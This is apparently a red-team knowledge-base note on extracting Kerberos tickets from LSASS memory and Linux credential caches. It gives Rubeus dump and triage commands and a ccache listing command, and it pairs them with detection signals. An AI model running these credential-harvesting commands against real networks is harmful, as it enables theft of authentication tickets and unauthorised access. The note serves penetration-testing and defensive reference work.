---
note_id: AD-3-01
title: "Kerberos ticket extraction"
type: technique
phase: cred
mitre: [T1558]
impact_tier: standard
state_modifying: false
tools: [rubeus, mimikatz, kekeo]
canvas_node_id: 3bbbc324cd6f
tags: [active-directory, technique, phase/cred, mitre/T1558]
---

# Kerberos ticket extraction

**MITRE:** `T1558`  |  **Phase:** `cred`  |  **Tools:** `rubeus`, `mimikatz`, `kekeo`
> **Detection:** LSA cache access; unusual 4769 patterns.

---

### Affected object / attribute
**Kerberos tickets** in LSASS memory.

### Concept (deep)
Dump tickets from memory for the current session or all sessions; harvest TGTs/TGSs for PTT.

### Commands
```bash
# ── Rubeus triage/dump ──────────────────────────────────────────────
Rubeus.exe triage
Rubeus.exe dump /nowrap

# ── Linux ccache ────────────────────────────────────────────────────
ls /tmp/krb5cc_*
```

### Detection
**Sysmon 10** on LSASS; **4768/4769** anomalies; LSA protection.

---

## Connections
- **Parent MOC:** [[03 - Credential Access]]
- **Upstream / Prerequisites:** [[M2 - Domain Foothold]] *(Kerberos cache)*
- **Downstream / Next Steps:** [[dMSA Ouroboros credential extraction]] *(delegation)*
- **Tools Used:** [[Rubeus]], [[mimikatz]], [[kekeo]]
- **Visual Map:** [[AD.canvas]]
